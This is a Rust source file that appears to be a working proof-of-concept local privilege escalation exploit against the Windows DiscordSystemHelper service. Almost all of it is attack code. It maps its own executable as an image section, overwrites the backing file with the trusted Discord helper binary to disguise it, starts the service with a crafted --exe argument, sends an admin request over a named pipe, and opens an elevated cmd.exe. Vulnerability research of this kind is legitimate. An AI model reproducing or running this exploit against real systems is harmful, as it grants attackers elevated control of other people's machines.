mod pipes;
mod services;

use std::{
    fs::File,
    io::Error,
    os::windows::{io::AsRawHandle, process::CommandExt},
    path::Path,
    process::Command,
    ptr::{null_mut, read_unaligned},
    time::{Duration, Instant},
};

use ntapi::{ntmmapi::NtCreateSection, ntobapi::NtClose};
use windows_sys::Win32::{
    Foundation::{CloseHandle, RtlNtStatusToDosError},
    Security::{
        GetSidSubAuthority, GetSidSubAuthorityCount, GetTokenInformation, SECURITY_MAX_SID_SIZE,
        TOKEN_ALL_ACCESS, TOKEN_MANDATORY_LABEL, TokenIntegrityLevel,
    },
    System::Threading::{CREATE_NEW_CONSOLE, GetCurrentProcess, OpenProcessToken},
};

use crate::{pipes::Pipe, services::ServiceManager};

const DISCORD_SYSTEM_HELPER_PATH: &str =
    "C:\\Program Files\\Common Files\\Discord\\Discord\\DiscordSystemHelper.exe";
const TARGET_FILE: &str = "definitely-the-real-discord.exe";

fn main() {
    if is_running_elevated() {
        _ = Command::new("cmd.exe")
            .creation_flags(CREATE_NEW_CONSOLE)
            .spawn();
        return;
    }

    scopeguard::defer!({
        // Try to clean up file after failures
        _ = std::fs::remove_file(TARGET_FILE);
    });

    let current_exe = match std::env::current_exe() {
        Ok(current_exe) => current_exe,
        Err(why) => {
            eprintln!("Failed to get current executable path: {why}");
            return;
        }
    };

    // 1. Copy the image we want to execute to a writable location (this can be anything)
    if let Err(why) = std::fs::copy(&current_exe, TARGET_FILE) {
        eprintln!("Failed to copy file to destination: {why}");
        return;
    }

    // 2. Open the target image with write access
    let mut file = match File::options().read(true).write(true).open(TARGET_FILE) {
        Ok(file) => file,
        Err(why) => {
            eprintln!("Failed to open writable handle to target file: {why}");
            return;
        }
    };

    // 3. Open the "trusted" binary so we can copy it's contents to the target image after mapping it
    let mut source_file = match File::options().read(true).open(DISCORD_SYSTEM_HELPER_PATH) {
        Ok(file) => file,
        Err(why) => {
            eprintln!("Failed to open trusted file for reading: {why}");
            return;
        }
    };

    // 4. Map the target image
    let mut section = null_mut();
    unsafe {
        let status = NtCreateSection(
            &mut section,
            0xF001F,
            null_mut(),
            null_mut(),
            0x2,
            0x1000000,
            file.as_raw_handle() as *mut _,
        );

        if status != 0 {
            eprintln!(
                "Failed to map target image: {}",
                std::io::Error::from_raw_os_error(RtlNtStatusToDosError(status) as i32)
            );

            return;
        }
    }

    scopeguard::defer!(unsafe {
        NtClose(section);
    });

    // 5. Copy the contents of the trusted binary to the target file
    if let Err(why) = std::io::copy(&mut source_file, &mut file) {
        eprintln!("Failed to overwrite target file: {why}");
        return;
    }

    // We no longer need the open file handles
    drop(source_file);
    drop(file);

    // From this point forwards executing the target binary will launch this app,
    // even though the actual contents of the file make it seem like it is that from "DiscordSystemHelper.exe"

    // Retrieve full path to our target binary to give to the system service
    let full_path = Path::new(TARGET_FILE)
        .canonicalize()
        .expect("failed to canonicalize path")
        .into_string()
        .expect("illegal path");
    let exe_param = format!("--exe={}", full_path.trim_prefix("\\\\?\\"));

    // Start the "DiscordSystemHelper" service
    let scm = match ServiceManager::connect() {
        Ok(scm) => scm,
        Err(why) => {
            eprintln!("Failed to open SCM: {}", to_io_error(why));
            return;
        }
    };

    if let Err(why) = scm.start_service("DiscordSystemHelper", &["--pipe=relaunch-lpe", &exe_param])
    {
        eprintln!("Failed to start the system service: {}", to_io_error(why));
        return;
    }

    // Perform the LPE
    let now = Instant::now();
    let pipe = loop {
        let Ok(pipe) =
            Pipe::connect_client("\\\\.\\pipe\\discord-system-helper-relaunch-lpe", 0x10000)
        else {
            if now.elapsed().as_secs() > 5 {
                eprintln!("Connecting to system helper service timed out");
                return;
            }

            std::thread::sleep(Duration::from_millis(10));
            continue;
        };

        break pipe;
    };

    if let Err(why) = pipe.write_all(b"{\"ClientAdminRequest\":{\"version\":1}}") {
        eprintln!("Failed to write to system service: {}", to_io_error(why));
        return;
    }

    // Give some time to launch cmd.exe so we can clean up our target file
    std::thread::sleep(Duration::from_millis(500));

    // Wait for response
    let mut buf = [0; 1024];
    let n = match pipe.read(&mut buf) {
        Ok(n) => n.bytes_read(),
        Err(why) => {
            eprintln!(
                "Failed to read response from system service: {}",
                to_io_error(why)
            );
            eprintln!("Exploitation might still have succeeded though");

            return;
        }
    };

    println!("{}", String::from_utf8_lossy(&buf[..n]));
}

fn is_running_elevated() -> bool {
    unsafe {
        let mut token_handle = null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_ALL_ACCESS, &mut token_handle) == 0 {
            return false;
        }

        scopeguard::defer!({
            CloseHandle(token_handle);
        });

        let mut ret = 0;
        let mut info_bytes = [0u8; SECURITY_MAX_SID_SIZE as usize + size_of::<u32>()];
        if GetTokenInformation(
            token_handle,
            TokenIntegrityLevel,
            info_bytes.as_mut_ptr() as *mut u8 as _,
            info_bytes.len() as _,
            &mut ret,
        ) == 0
        {
            return false;
        }

        let label = info_bytes.as_ptr() as *const TOKEN_MANDATORY_LABEL;
        let psid = read_unaligned(label).Label.Sid;
        if psid.is_null() {
            return false;
        }

        let count = read_unaligned(GetSidSubAuthorityCount(psid));
        let level = read_unaligned(GetSidSubAuthority(psid, count as u32 - 1));

        level > 0x2000
    }
}

fn to_io_error(code: u32) -> Error {
    Error::from_raw_os_error(code as i32)
}
